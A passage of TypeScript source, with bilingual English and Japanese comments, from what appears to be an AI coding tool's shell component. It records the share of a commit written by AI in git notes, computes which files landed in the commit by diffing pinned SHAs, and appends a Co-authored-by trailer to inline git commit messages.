      // Pin the read to the captured `postHead` SHA, NOT the symbolic
      // `HEAD`, for the same TOCTOU reason `buildGitNotesCommand`
      // does: a post-commit hook or chained command can advance HEAD
      // between our postHead capture and these reads, and a symbolic
      // `git show HEAD:<rel>` would then compare against the WRONG
      // commit's content and spuriously drop entries.
      //
      // 日本語
      // 「コミットされた」内容が AI の最後の書き込みの記録から変わっている追跡エントリを落とす — ユーザーが外部エディタで
      // 貼り付けて置き換えた、`git checkout` を実行した、その他 Edit/Write ツールの外でファイルを変更したケースを捕まえる。
      // 作業ツリーではなくコミットされた blob に対して検証する: ユーザーは AI の内容を `git add` した後、追加の未ステージ
      // 編集をしてから `git commit` できる — そのコミットの blob は AI の記録したハッシュと一致するが、作業ツリーのファイルは
      // 一致しない。作業ツリーとの比較だと、正当に AI 由来のコミットでエントリを落としてしまう。
      //
      // 読み取りはシンボリックな `HEAD` ではなく、取得済みの `postHead` の SHA に固定する。`buildGitNotesCommand` と同じ
      // TOCTOU の理由: post-commit フックや連鎖コマンドが postHead の取得とこれらの読み取りの間に HEAD を進めうるので、
      // シンボリックな `git show HEAD:<rel>` だと「誤った」コミットの内容と比較し、エントリを誤って落としてしまう。
      attributionService.validateAgainst((absPath) => {
        // ONLY check files that landed in this commit. Anything else
        // (unstaged AI work, files in other directories) returns null
        // so validateAgainst leaves them alone.
        // このコミットに入ったファイル「だけ」を確認する。それ以外（未ステージの AI 作業、他ディレクトリのファイル）は
        // null を返し、validateAgainst がそれらに手を付けないようにする。
        if (!committedScope.has(absPath)) return null;
        const rel = path
          .relative(canonicalBase, absPath)
          .split(path.sep)
          .join('/');
        if (!rel || rel.startsWith('..')) return null;
        try {
          return childProcess
            .execFileSync('git', ['show', `${postHead}:${rel}`], {
              cwd,
              timeout: 2000,
              windowsHide: true,
              stdio: ['ignore', 'pipe', 'ignore'],
              maxBuffer: 16 * 1024 * 1024,
            })
            .toString('utf-8');
        } catch {
          // No committed content (deleted file, file not in the
          // commit, or git error) — leave the entry alone.
          // コミットされた内容が無い（削除されたファイル、コミットに含まれないファイル、git のエラー）— エントリはそのままにする。
          return null;
        }
      });

      // Recompute the committed set after validation: dropped entries
      // shouldn't appear in the per-file payload OR in the partial
      // clear set (they were already deleted from fileAttributions).
      // 検証後にコミットされた集合を再計算する: 落としたエントリは、ファイル単位のペイロードにも部分クリアの集合にも
      // 現れるべきではない（すでに fileAttributions から削除されている）。
      committedAbsolutePaths = attributionService.matchCommittedFiles(
        stagedInfo.files,
        canonicalBase,
      );

      // No file in this commit was AI-touched in the current session.
      // Writing a note anyway would emit an all-zero "0% AI" payload
      // attached to a commit that legitimately had no AI involvement
      // — actively misleading. Skip the note; the partial clear in
      // the finally block is a no-op (empty set) so unrelated pending
      // attributions stay tracked for a later commit.
      // このコミットのどのファイルも、現在のセッションで AI が触れていない。それでも note を書くと、正当に AI が関与して
      // いないコミットに全ゼロの「0% AI」ペイロードを付けることになり、積極的に誤解を招く。note はスキップする。
      // finally ブロックの部分クリアは何もしない（空集合）ので、無関係な保留中の帰属は後のコミットのために追跡され続ける。
      if (committedAbsolutePaths.size === 0) {
        return null;
      }

      // Toggle gate AFTER computing committedAbsolutePaths so the
      // finally block still does a proper partial clear of files
      // that just landed. Without this, a user who turned off
      // attribution would have those just-committed files' tracked
      // AI work sit in the singleton; flipping the toggle back on
      // and committing the same file again would re-attribute the
      // earlier (already-committed) AI edits to the new commit.
      // 設定によるゲートは committedAbsolutePaths の計算「後」に置き、finally ブロックがコミットされたばかりのファイルを
      // 適切に部分クリアできるようにする。これが無いと、帰属付与を無効にしたユーザーでは、コミット済みファイルの追跡中の
      // AI 作業がシングルトンに残り、設定を再度有効にして同じファイルをコミットすると、以前の（コミット済みの）AI 編集を
      // 新しいコミットに再帰属させてしまう。
      const gitCoAuthorSettings = this.config.getGitCoAuthor();
      if (!gitCoAuthorSettings.commit) {
        // Toggle-off but the commit landed — partial-clear the files
        // that just landed so re-enabling later doesn't re-attribute
        // earlier (already-committed) AI edits to a future commit.
        // 設定は無効だがコミットは作られた — コミットされたばかりのファイルを部分クリアし、後で再度有効にしても以前の
        // （コミット済みの）AI 編集を将来のコミットに再帰属させないようにする。
        shouldClear = committedAbsolutePaths;
        return null;
      }

      const note = attributionService.generateNotePayload(
        stagedInfo,
        baseDir,
        this.config.getModel(),
      );
      // Pin the note to the SHA we captured at commit-detection time
      // (`postHead`) rather than the symbolic `HEAD`. A post-commit
      // hook, chained `git commit && git tag -m ...`, or parallel
      // process can advance HEAD between that capture and this
      // execFile — without the SHA pin, `-f` would silently land the
      // note on the wrong commit.
      //
      // 日本語
      // note はシンボリックな `HEAD` ではなく、コミット検出時に取得した SHA（`postHead`）に固定する。post-commit フック、
      // 連鎖した `git commit && git tag -m ...`、並行プロセスが、その取得とこの execFile の間に HEAD を進めうる —
      // SHA で固定しないと、`-f`（強制上書き）が note を誤ったコミットに黙って付けてしまう。
      // 【補足】buildGitNotesCommand（../services/attributionTrailer.ts）は `git notes` 用の argv を組み立て、
      // ペイロードが大きすぎる場合は null を返す（下の分岐でスキップする）。
      const notesCommand = buildGitNotesCommand(note, postHead);

      if (!notesCommand) {
        debugLogger.warn(
          'AI attribution note too large, skipping git notes attachment',
        );
        warning =
          'AI attribution note skipped: payload exceeded the 30 KB ' +
          'size cap (large generated-file exclusion list?). ' +
          'Co-authored-by trailer is unaffected.';
        // Leave per-file state intact: the user might `git commit
        // --amend` after pruning excluded paths, and partial-clearing
        // here would erase the data they'd need to retry.
        // ファイル単位の状態はそのまま残す: ユーザーは除外パスを整理した後に `git commit --amend` するかもしれず、
        // ここで部分クリアすると再試行に必要なデータを消してしまう。
        return warning;
      }

      // 【補足】次のコメントの訳: argv 付きの execFile を（ShellExecutionService ではなく）使い、JSON の note がシェルの
      // クォート処理を一切受けないようにする — 以前使っていた bash 形式のエスケープが cmd.exe / PowerShell では無効な
      // Windows で重要。5 秒のタイムアウトで、固まったリポジトリがユーザーに見えるターンを止めないようにする。
      // Use execFile with argv (rather than ShellExecutionService) so the
      // JSON note isn't subjected to shell quoting at all — important on
      // Windows where the bash-style escape used previously is invalid
      // for cmd.exe / PowerShell. 5s timeout keeps a wedged repo from
      // stalling the user-visible turn.
      const { exitCode, output, timedOut } = await new Promise<{
        exitCode: number | null;
        output: string;
        timedOut: boolean;
      }>((resolve) => {
        const child = childProcess.execFile(
          notesCommand.command,
          notesCommand.args,
          { cwd, timeout: 5000, windowsHide: true },
          (error, stdout, stderr) => {
            const merged = (stdout || '') + (stderr || '');
            if (error) {
              // execFile signals timeout via either `error.killed === true`
              // + `error.signal === 'SIGTERM'` (default kill), or
              // `error.code === 'ETIMEDOUT'` on some platforms. Detect
              // both so the caller's warning can name the actual cause
              // ("timed out") instead of mislabeling it as exit-code 1.
              // execFile はタイムアウトを `error.killed === true` + `error.signal === 'SIGTERM'`（既定の kill）か、
              // 一部のプラットフォームでは `error.code === 'ETIMEDOUT'` で通知する。両方を検出し、呼び出し側の警告が
              // 終了コード 1 と誤表示せずに実際の原因（「タイムアウト」）を示せるようにする。
              const errno = error as NodeJS.ErrnoException & {
                killed?: boolean;
                signal?: string | null;
              };
              const isTimeout =
                errno.code === 'ETIMEDOUT' ||
                (errno.killed === true && errno.signal === 'SIGTERM');
              const code =
                typeof errno.code === 'number'
                  ? (errno.code as unknown as number)
                  : null;
              resolve({
                exitCode: code ?? 1,
                output: merged,
                timedOut: isTimeout,
              });
            } else {
              resolve({ exitCode: 0, output: merged, timedOut: false });
            }
          },
        );
        child.on('error', () => {});
      });

      if (exitCode !== 0) {
        if (timedOut) {
          debugLogger.warn(`git notes timed out after 5s: ${output}`);
          warning =
            'AI attribution note skipped: `git notes add` timed out ' +
            'after 5s' +
            (output ? ` (${output.trim().slice(0, 120)})` : '') +
            '. Co-authored-by trailer is unaffected.';
        } else {
          debugLogger.warn(`git notes exited with code ${exitCode}: ${output}`);
          warning =
            `AI attribution note skipped: \`git notes add\` exited ${exitCode}` +
            (output ? ` (${output.trim().slice(0, 120)})` : '') +
            '. Co-authored-by trailer is unaffected.';
        }
        // Note didn't land — leave per-file state intact so the user
        // can amend the commit (or manually run `git notes add`)
        // without losing attribution data they'd need to reproduce.
        // note が付かなかった — ファイル単位の状態はそのまま残し、ユーザーが再現に必要な帰属データを失わずに
        // コミットを amend（または手動で `git notes add` を実行）できるようにする。
      } else {
        debugLogger.debug(
          `Attached AI attribution note: ${note.summary.aiPercent}% AI, ${note.summary.totalFilesTouched} file(s)`,
        );
        // Successful note write — partial-clear the just-committed
        // files so a later commit doesn't re-attribute them.
        // note の書き込み成功 — コミットされたばかりのファイルを部分クリアし、後のコミットで再帰属させないようにする。
        shouldClear = committedAbsolutePaths;
      }
    } catch (err) {
      debugLogger.warn(
        `Failed to attach AI attribution note: ${getErrorMessage(err)}`,
      );
      warning =
        `AI attribution note skipped: ${getErrorMessage(err).slice(0, 120)}. ` +
        'Co-authored-by trailer is unaffected.';
    } finally {
      // Partial clear: only drop tracking for files that landed in
      // this commit AND the note write actually succeeded (or the
      // user disabled the toggle). `shouldClear` stays null when the
      // note was skipped (oversized payload, non-zero exit, exception)
      // so the user can amend & retry without their per-file
      // attribution being silently destroyed first. When `shouldClear`
      // is null, just snapshot the prompt counter — DON'T
      // wholesale-clear, since that would erase pending AI edits for
      // files the user never staged in this commit.
      // 部分クリア: 追跡をやめるのは、このコミットに入り「かつ」note の書き込みが実際に成功した（またはユーザーが設定を
      // 無効にした）ファイルだけ。note がスキップされた場合（ペイロード過大、0 以外の終了、例外）は `shouldClear` が
      // null のままなので、ユーザーはファイル単位の帰属を先に黙って消されることなく amend して再試行できる。
      // `shouldClear` が null のときはプロンプトのカウンタだけスナップショットする — 丸ごとクリアはしない。それをすると、
      // ユーザーがこのコミットでステージしなかったファイルの保留中の AI 編集まで消してしまうため。
      if (shouldClear) {
        attributionService.clearAttributedFiles(shouldClear);
      } else {
        attributionService.noteCommitWithoutClearing();
      }
    }
    return warning;
  }

  /**
   * Get information about files in the just-landed commit by diffing
   * the captured `postHead` against its parent (`${postHead}~1`), or
   * for amend against `preHead` (the captured pre-amend SHA). All
   * probes/diffs are SHA-pinned so a post-commit hook moving HEAD
   * between this call and the eventual `git notes` write can't make
   * the note describe a different commit than it attaches to.
   *
   * Returns:
   * - A populated `StagedFileInfo` when analysis succeeded.
   * - An empty `StagedFileInfo` when the commit truly has no files
   *   (e.g. `--allow-empty`). The caller does a no-op partial clear so
   *   pending AI attributions stay tracked for the next real commit.
   * - `null` when analysis itself failed (shallow clone with no parent
   *   object, --amend with `preHead === null` or unresolvable `preHead`,
   *   partial diff failure, exception).
   *   The caller treats this as "could not determine the committed
   *   set" and falls back to `noteCommitWithoutClearing()` — snapshots
   *   the prompt counter but leaves per-file attribution intact, so
   *   pending AI edits for files NOT in the just-committed set don't
   *   get wiped along with the analysis failure. (The just-committed
   *   file's stale entry may re-attribute on a later commit; that's
   *   the smaller evil compared to wholesale loss.)
   *
   * 日本語
   * 作られたばかりのコミットのファイル情報を、取得済みの `postHead` をその親（`${postHead}~1`）と比較して、amend の
   * 場合は `preHead`（取得済みの amend 前の SHA）と比較して求める。すべての確認・差分取得は SHA で固定しているので、
   * この呼び出しと最終的な `git notes` 書き込みの間に post-commit フックが HEAD を動かしても、note が付く先とは別の
   * コミットを note が説明することはない。
   *
   * 戻り値:
   * - 解析に成功した場合は、中身の入った `StagedFileInfo`。
   * - コミットに本当にファイルが無い場合（例: `--allow-empty`）は、空の `StagedFileInfo`。呼び出し側は何もしない
   *   部分クリアを行うので、保留中の AI 帰属は次の本当のコミットのために追跡され続ける。
   * - 解析自体が失敗した場合（親オブジェクトの無い shallow clone、`preHead === null` または解決できない `preHead` での
   *   --amend、差分取得の一部失敗、例外）は `null`。呼び出し側はこれを「コミットされた集合を判定できなかった」とみなし、
   *   `noteCommitWithoutClearing()` にフォールバックする — プロンプトのカウンタはスナップショットするがファイル単位の
   *   帰属はそのまま残すので、コミットされたばかりの集合に「含まれない」ファイルの保留中の AI 編集が、解析失敗に
   *   巻き込まれて消えることはない。（コミットされたばかりのファイルの古いエントリが後のコミットで再帰属されうるが、
   *   丸ごと失うことに比べれば小さな害である。）
   */
  private async getCommittedFileInfo(
    cwd: string,
    isAmend: boolean,
    postHead: string,
    preHead: string | null,
  ): Promise<StagedFileInfo | null> {
    const empty: StagedFileInfo = {
      files: [],
      diffSizes: new Map(),
      deletedFiles: new Set(),
      renamedFiles: new Map(),
    };

    // Distinguish a successful git command with no output (e.g.
    // `--allow-empty` -> empty `--name-only` listing) from a failed
    // git command (silenced by ShellExecutionService) so the caller
    // can choose between the empty-commit sentinel and the analysis-
    // failure sentinel. Returning the same `''` for both used to
    // alias `--allow-empty` to a `--name-only` failure, which left
    // pending attributions tracked across the just-committed file
    // and re-attributed it on the next commit.
    //
    // 日本語
    // 「出力の無い成功した git コマンド」（例: `--allow-empty` → `--name-only` の一覧が空）と「失敗した git コマンド」
    // （ShellExecutionService に握りつぶされる）を区別し、呼び出し側が「空コミット」の番兵値と「解析失敗」の番兵値を
    // 選び分けられるようにする。以前は両方に同じ `''` を返していたため、`--allow-empty` と `--name-only` の失敗が
    // 同一視され、コミットされたばかりのファイルの保留中の帰属が追跡され続けて、次のコミットに再帰属されていた。
    // 【補足】runGit は成功（終了コード 0）なら出力文字列、失敗なら null を返す。5 秒で中断する。
    const runGit = async (args: string): Promise<string | null> => {
      const handle = await ShellExecutionService.execute(
        `git ${args}`,
        cwd,
        () => {},
        AbortSignal.timeout(5000),
        false,
        {},
      );
      const r = await handle.result;
      return r.exitCode === 0 ? r.output : null;
    };

    try {
      // SHA-pin every probe and diff to the captured `postHead` (and
      // `preHead` for amend). Using symbolic `HEAD` here would re-open
      // the same TOCTOU class that the `git notes` write was already
      // pinned against: between this analysis phase and the note write,
      // a post-commit hook (husky/lefthook auto-amend, sign-off, signed
      // commits adjustment), a chained `git tag -m ...`, or a parallel
      // git process can advance HEAD — and then `HEAD~1..HEAD` /
      // `diff-tree HEAD` would describe whatever commit HEAD now
      // points at, while the note still attaches to the original
      // `postHead`. The result is a note on commit A whose contents
      // describe commit B. Pinning to `postHead` keeps the analysis
      // and the note consistent.
      //
      // The three calls are independent — fan out so we don't pay the
      // spawn latency serially. Same for the three diff calls below
      // once we know which form to use.
      // - `rev-parse --verify ${postHead}~1`: probe whether the parent
      //   OBJECT is locally available (fails in shallow clones where
      //   the parent was pruned).
      // - `log -1 --pretty=%P ${postHead}`: read the parent SHA from
      //   the commit metadata. Works regardless of shallow status
      //   because the parent SHA is recorded on the commit itself, not
      //   derived by walking. Empty output = postHead is a true root
      //   commit. Non-empty output = postHead has a parent (whether or
      //   not its object is locally available).
      // - `rev-parse --show-toplevel`: capture the repo root (HEAD-
      //   independent).
      //
      // `rev-list --count` looks tempting as a "is this a root
      // commit?" probe but it returns 1 in a depth-1 shallow clone
      // (only the local object is reachable), aliasing the shallow
      // and root cases. The parent-SHA approach disambiguates them
      // correctly.
      //
      // 日本語
      // すべての確認と差分取得を、取得済みの `postHead`（amend なら `preHead` も）に SHA で固定する。ここでシンボリックな
      // `HEAD` を使うと、`git notes` の書き込みですでに塞いだのと同じ種類の TOCTOU（確認時と使用時のずれ）を再び
      // 開いてしまう: この解析段階と note の書き込みの間に、post-commit フック（husky/lefthook による自動 amend、
      // sign-off、署名付きコミットの調整）、連鎖した `git tag -m ...`、並行する git プロセスが HEAD を進めうる —
      // そうなると `HEAD~1..HEAD` / `diff-tree HEAD` は HEAD が今指しているコミットを説明する一方、note は元の
      // `postHead` に付く。結果としてコミット A に付いた note がコミット B の内容を説明することになる。`postHead` に
      // 固定すれば解析と note の整合性が保たれる。
      //
      // 3 つの呼び出しは互いに独立なので、並列に実行して（fan out）プロセス起動の待ち時間を直列に払わないようにする。
      // 下の 3 つの差分取得も、どの形式を使うか決まった後は同様。
      // - `rev-parse --verify ${postHead}~1`: 親の「オブジェクト」がローカルにあるかを確認する（親が刈り込まれた
      //   shallow clone では失敗する）。
      // - `log -1 --pretty=%P ${postHead}`: コミットのメタデータから親の SHA を読む。親の SHA は走査で導くのではなく
      //   コミット自体に記録されているので、shallow かどうかに関係なく動く。出力が空 = postHead は本当のルートコミット。
      //   出力が空でない = postHead に親がある（そのオブジェクトがローカルにあるかどうかは問わない）。
      // - `rev-parse --show-toplevel`: リポジトリのルートを取得する（HEAD には依存しない）。
      //
      // 「ルートコミットか？」の確認に `rev-list --count` を使いたくなるが、深さ 1 の shallow clone では 1 を返す
      // （ローカルのオブジェクトにしか到達できない）ので、shallow とルートのケースが区別できない。親 SHA を使う方式なら
      // 正しく区別できる。
      // 【補足】`Promise.all([...])` は複数の Promise を並行に待ち、結果を配列で返す（分割代入で受け取っている）。
      const [hasParentOutput, parentShaOutput, repoRootOutput] =
        await Promise.all([
          runGit(`rev-parse --verify ${postHead}~1`),
          runGit(`log -1 --pretty=%P ${postHead}`),
          runGit('rev-parse --show-toplevel'),
        ]);
      // `rev-parse --verify <sha>~1` is allowed to fail (shallow
      // clone, true root commit) — treat null and '' uniformly.
      // `rev-parse --verify <sha>~1` は失敗してもよい（shallow clone、本当のルートコミット）— null と '' を同じに扱う。
      const hasParent = hasParentOutput !== null && hasParentOutput.length > 0;
      // `log -1 --pretty=%P <sha>` MUST succeed; if git can't read
      // postHead's metadata we have no way to tell shallow apart from
      // a real root commit. Bail.
      // `log -1 --pretty=%P <sha>` は成功しなければならない。git が postHead のメタデータを読めないなら、shallow と
      // 本当のルートコミットを区別する手段が無いので打ち切る。
      if (parentShaOutput === null) {
        debugLogger.warn(
          'getCommittedFileInfo: log -1 --pretty=%P <postHead> failed; ' +
            'cannot distinguish shallow clone from true root commit.',
        );
        return null;
      }
      const isTrueRootCommit = parentShaOutput.trim().length === 0;
      // Shallow clone: postHead has a parent recorded but the object
      // isn't local. Bail rather than over-attribute via --root.
      // shallow clone: postHead には親が記録されているがオブジェクトがローカルに無い。--root で過剰に帰属させるより
      // 打ち切る（--root だとコミット内容全体を帰属させてしまう）。
      if (!hasParent && !isTrueRootCommit) {
        debugLogger.warn(
          'getCommittedFileInfo: <postHead>~1 unreadable but commit is not ' +
            'the true root (shallow clone?); skipping attribution to avoid ' +
            'attributing the entire commit contents.',
        );
        return null;
      }
      // Capture the repo root so the attribution service can
      // reconcile paths from `git diff` (relative to the toplevel)
      // against absolute paths recorded by the edit/write tools.
      // Using the configured target directory as base would zero out
      // attribution for any file outside it. Tolerate failure (null
      // -> empty string -> caller falls back to targetDir).
      // リポジトリのルートを取得し、帰属サービスが `git diff` のパス（トップレベルからの相対）と、edit/write ツールが
      // 記録した絶対パスを突き合わせられるようにする。設定上の対象ディレクトリを基準にすると、その外にあるファイルの
      // 帰属がゼロになってしまう。失敗は許容する（null → 空文字列 → 呼び出し側が targetDir にフォールバック）。
      const repoRoot = (repoRootOutput ?? '').trim();

      // Choose the diff range:
      // - amend: `${preHead}..${postHead}` — the actual amend delta.
      //   `preHead` was captured BEFORE the user's command ran and so
      //   points at the original (pre-amend) commit. The amend rewrote
      //   that commit into postHead; diffing them captures only what
      //   changed in this amend, not the entire amended commit's
      //   contents (which `${postHead}~1..${postHead}` would falsely
      //   include — postHead's parent is the original's parent, so
      //   diffing against it spans both commits' worth of changes).
      // - has parent: `${postHead}~1..${postHead}` — pin both ends.
      //   We do NOT use `${preHead}..${postHead}` here: in chains like
      //   `git reset HEAD~3 && git commit`, preHead points well above
      //   postHead's parent and the diff would include the reset-away
      //   commits as deletions, dramatically over-attributing.
      // - root commit: `diff-tree --root <postHead>` against the empty
      //   tree.
      //
      // 日本語
      // 差分の範囲を選ぶ:
      // - amend: `${preHead}..${postHead}` — 実際の amend 差分。`preHead` はユーザーのコマンド実行「前」に取得したので、
      //   元の（amend 前の）コミットを指す。amend はそのコミットを postHead に書き換えたので、両者を比較すればこの amend で
      //   変わった部分だけが得られ、amend 後のコミット内容全体にはならない（`${postHead}~1..${postHead}` だと誤ってそれを
      //   含んでしまう — postHead の親は元コミットの親なので、それとの差分は両コミット分の変更に及ぶ）。
      // - 親がある: `${postHead}~1..${postHead}` — 両端を固定する。ここで `${preHead}..${postHead}` は使わない:
      //   `git reset HEAD~3 && git commit` のようなチェーンでは preHead が postHead の親よりかなり上を指し、差分に
      //   reset で捨てたコミットが削除として含まれ、帰属が大幅に過大になる。
      // - ルートコミット: 空のツリーに対する `diff-tree --root <postHead>`。
      let diffArgs: { name: string; status: string; numstat: string };
      if (isAmend) {
        // For amend, the pre-amend SHA we need is `preHead`. It must
        // be non-null (caller's `attributableInCwd` gate already
        // captured it for any commit attempt); a missing preHead means
        // a brand-new repo where amend isn't meaningful anyway.
        // amend で必要な amend 前の SHA は `preHead`。これは null でないはず（呼び出し側の `attributableInCwd` ゲートが、
        // コミットの試みにはすでに取得している）。preHead が無いのは新規リポジトリで、そもそも amend に意味が無い。
        if (preHead === null) {
          debugLogger.warn(
            'getCommittedFileInfo: --amend with no preHead; skipping ' +
              'attribution note (cannot determine amend delta).',
          );
          return null;
        }
        // Verify the pre-amend SHA still resolves. preHead is captured
        // synchronously before spawn, but a concurrent `git gc` /
        // `git prune` could in principle remove the object before we
        // try to diff against it.
        // amend 前の SHA がまだ解決できるか確認する。preHead は起動前に同期的に取得しているが、並行する `git gc` /
        // `git prune` が、差分を取る前にそのオブジェクトを消すことは理論上ありうる。
        const preHeadProbe = await runGit(`rev-parse --verify ${preHead}`);
        if (preHeadProbe === null || preHeadProbe.length === 0) {
          debugLogger.warn(
            'getCommittedFileInfo: --amend preHead unresolvable; skipping ' +
              'attribution note (cannot determine amend delta).',
          );
          return null;
        }
        diffArgs = {
          name: `diff --find-renames --name-only ${preHead} ${postHead}`,
          status: `diff --find-renames --name-status ${preHead} ${postHead}`,
          numstat: `diff --find-renames --numstat ${preHead} ${postHead}`,
        };
      } else if (hasParent) {
        diffArgs = {
          name: `diff --find-renames --name-only ${postHead}~1 ${postHead}`,
          status: `diff --find-renames --name-status ${postHead}~1 ${postHead}`,
          numstat: `diff --find-renames --numstat ${postHead}~1 ${postHead}`,
        };
      } else {
        diffArgs = {
          name: `diff-tree --root --find-renames --no-commit-id -r --name-only ${postHead}`,
          status: `diff-tree --root --find-renames --no-commit-id -r --name-status ${postHead}`,
          numstat: `diff-tree --root --find-renames --no-commit-id -r --numstat ${postHead}`,
        };
      }
      const [nameOutput, statusOutput, numstatOutput] = await Promise.all([
        runGit(diffArgs.name),
        runGit(diffArgs.status),
        runGit(diffArgs.numstat),
      ]);

      // ANY of the three diffs failing (null) is an analysis failure,
      // NOT an empty commit. Without this check, a `--name-only` that
      // failed silently used to alias to `--allow-empty`, leaving the
      // just-committed file's tracked AI edit in the singleton and
      // re-attributing it to the next commit.
      // 3 つの差分のいずれかが失敗（null）したら、それは空コミットではなく解析失敗である。このチェックが無かった頃は、
      // 黙って失敗した `--name-only` が `--allow-empty` と同一視され、コミットされたばかりのファイルの追跡中の AI 編集が
      // シングルトンに残り、次のコミットに再帰属されていた。
      if (
        nameOutput === null ||
        statusOutput === null ||
        numstatOutput === null
      ) {
        debugLogger.warn(
          'getCommittedFileInfo: one or more diff calls failed; ' +
            'cannot distinguish empty commit from analysis failure.',
        );
        return null;
      }

      const files = nameOutput
        .split('\n')
        .map((f) => f.trim())
        .filter(Boolean);
      if (files.length === 0) return empty;

      // Get deleted files
      // 削除されたファイルを取得する。
      // 【補足】`--name-status` の各行は `D\t<path>`（削除）や `R<類似度>\t<旧>\t<新>`（リネーム）の形式。
      const deletedFiles = new Set<string>();
      const renamedFiles = new Map<string, string>();
      for (const line of statusOutput.split('\n')) {
        if (line.startsWith('D\t')) {
          deletedFiles.add(line.slice(2).trim());
          continue;
        }
        const parts = line.split('\t');
        const status = parts[0] ?? '';
        if (status.startsWith('R') && parts.length >= 3) {
          renamedFiles.set(parts[1]!.trim(), parts[2]!.trim());
        }
      }

      // Get diff sizes from numstat output. Bail if `--numstat`
      // returned nothing while `--name-only` succeeded — that's the
      // partial-failure signal for `Promise.all`, and writing a note
      // anyway would force every file's diffSize to 0, then
      // generateNotePayload would clamp aiChars to 0 and emit a
      // structurally valid but factually wrong all-zero attribution.
      // numstat の出力から差分サイズを得る。`--name-only` が成功したのに `--numstat` が何も返さなかったら打ち切る —
      // それは `Promise.all` の部分的な失敗のシグナルであり、それでも note を書くと全ファイルの diffSize が 0 になり、
      // generateNotePayload が aiChars を 0 に抑えて、構造的には正しいが事実として誤った全ゼロの帰属を出してしまう。
      const diffSizes = parseNumstat(numstatOutput);
      if (diffSizes.size === 0) {
        debugLogger.warn(
          'getCommittedFileInfo: --numstat returned empty while ' +
            '--name-only listed files; skipping attribution note to ' +
            'avoid emitting all-zero AI percentages.',
        );
        return null;
      }

      return {
        files,
        diffSizes,
        deletedFiles,
        renamedFiles,
        repoRoot: repoRoot.length > 0 ? repoRoot : undefined,
      };
    } catch {
      return null;
    }
  }

  /**
   * Append a configured `Co-authored-by:` trailer to `git commit`
   * commands when the commit co-author feature is enabled. No-op for
   * commands that don't carry an inline `-m`/`-am` message (those open
   * an editor, which we don't try to rewrite).
   *
   * 日本語
   * コミットの co-author 機能が有効なとき、`git commit` コマンドに設定済みの `Co-authored-by:` トレーラーを追記する。
   * インラインの `-m`/`-am` メッセージを持たないコマンド（エディタを開くもの。書き換えは試みない）には何もしない。
   * 【補足】execute() と executeBackground() から（サンドボックス外のとき）addAttributionToPR と組み合わせて呼ばれ、書き換え後の文字列が
   * 実際に実行される。手順: 設定確認 → bash か確認 → コミットのセグメント特定 → コメント除去 → 最後の -m を選択
   * → `$(` を含めば断念 → メッセージ末尾にトレーラーを連結して元のコマンドへ戻す。
   */
  private addCoAuthorToGitCommit(command: string): string {
    // Check if commit co-author feature is enabled
    // コミットの co-author 機能が有効か確認する。
    const gitCoAuthorSettings = this.config.getGitCoAuthor();

    if (!gitCoAuthorSettings.commit) {
      return command;
    }

    // Same shell-type guard as addAttributionToPR — bash escaping is
    // wrong for cmd/PowerShell. Gating on the active shell rather than
    // the OS platform keeps Windows + Git Bash users (where
    // getShellConfiguration() reports shell:'bash') working.
    // addAttributionToPR と同じシェル種別のガード — bash のエスケープは cmd/PowerShell では誤りになる。OS ではなく
    // 実際に使うシェルで判定するので、Windows + Git Bash のユーザー（getShellConfiguration() が shell:'bash' を返す）
    // でも動作する。
    if (getShellConfiguration().shell !== 'bash') {
      return command;
    }

    // Shell-aware detection — a raw regex would falsely match quoted
    // text such as `echo "git commit"` and hand a corrupted command
    // (with the trailer mid-string) back to the executor. The
    // in-cwd check is what we want here: only inject the
    // trailer when we're confident the commit lands in our cwd.
    // シェルの文法を考慮した検出 — 生の正規表現だと `echo "git commit"` のようなクォート内のテキストに誤って一致し、
    // （文字列の途中にトレーラーが入った）壊れたコマンドを実行側に渡してしまう。ここで必要なのは cwd 内かの判定で、
    // コミットが cwd に入ると確信できるときだけトレーラーを注入する。
    const segmentRange = findAttributableCommitSegment(
      command,
      this.params.directory || this.config.getTargetDir(),
    );
    if (!segmentRange) {
      return command;
    }

    // Handle different git commit patterns:
    // Match -m "message" or -m 'message', including combined flags like -am
    // Use separate patterns to avoid ReDoS (catastrophic backtracking).
    // The regex tolerates `-m"msg"` shorthand (no space) — bash accepts
    // both `-m foo` and `-mfoo`, and we shouldn't silently skip the
    // shorthand form.
    //
    // The regex is scoped to the actual `git commit` segment (not the
    // whole compound command) so a later `git tag -a v1 -m "..."` in
    // the same chain can't be mistaken for the commit message.
    //
    // Pattern breakdown:
    //   -[a-zA-Z]*m  matches -m, -am, -nm, etc. (combined short flags)
    //   \s*          matches optional whitespace after the flag
    //   [^"\\]       matches any char except double-quote and backslash
    //   \\.          matches escape sequences like \" or \\
    //   (?:...|...)* matches normal chars or escapes, repeated
    // Match both the short form (`-m`, `-am`, combined short flags)
    // and git's long alias `--message` (with optional `=` separator:
    // `--message="..."`). Inner alternation is non-capturing so the
    // existing `[full, prefix, body]` destructure still applies.
    //
    // 日本語
    // さまざまな git commit の書き方に対応する:
    // -m "message" や -m 'message' に一致させる（-am のようなまとめたフラグも含む）。
    // ReDoS（壊滅的なバックトラッキング）を避けるため、パターンは別々に分ける。
    // 正規表現は `-m"msg"` の省略形（空白なし）も許容する — bash は `-m foo` と `-mfoo` の両方を受け付けるので、
    // 省略形を黙ってスキップすべきではない。
    //
    // 正規表現の適用範囲は（複合コマンド全体ではなく）実際の `git commit` セグメントに限定するので、同じチェーン内の
    // 後続の `git tag -a v1 -m "..."` をコミットメッセージと取り違えることはない。
    //
    // パターンの内訳:
    //   -[a-zA-Z]*m  -m、-am、-nm などに一致（まとめた短縮フラグ）
    //   \s*          フラグの後の任意の空白に一致
    //   [^"\\]       ダブルクォートとバックスラッシュ以外の任意の文字に一致
    //   \\.          \" や \\ のようなエスケープシーケンスに一致
    //   (?:...|...)* 通常の文字またはエスケープの繰り返しに一致
    // 短縮形（`-m`、`-am`、まとめた短縮フラグ）と、git の長い別名 `--message`（`=` 区切りも可:
    // `--message="..."`）の両方に一致させる。内側の選択は非キャプチャなので、既存の `[full, prefix, body]` の
    // 分割代入はそのまま使える。
    const FLAG_PREFIX = `(?:-[a-zA-Z]*m|--message)\\s*=?\\s*`;
    const doubleQuotePattern = new RegExp(
      `(${FLAG_PREFIX})"((?:[^"\\\\]|\\\\.)*)"`,
      'g',
    );
    // Bash single quotes can't be escaped, so apostrophes inside a
    // single-quoted message use the close-escape-reopen form `'\''`
    // (e.g. `git commit -m 'don'\''t'`). The inner alternation matches
    // either a non-apostrophe character or that escape sequence as a
    // whole, so the trailer lands at the true end of the body — at the
    // FINAL closing `'` after the user's content — rather than after
    // the first interior apostrophe. Mirrors `bodySinglePattern` in
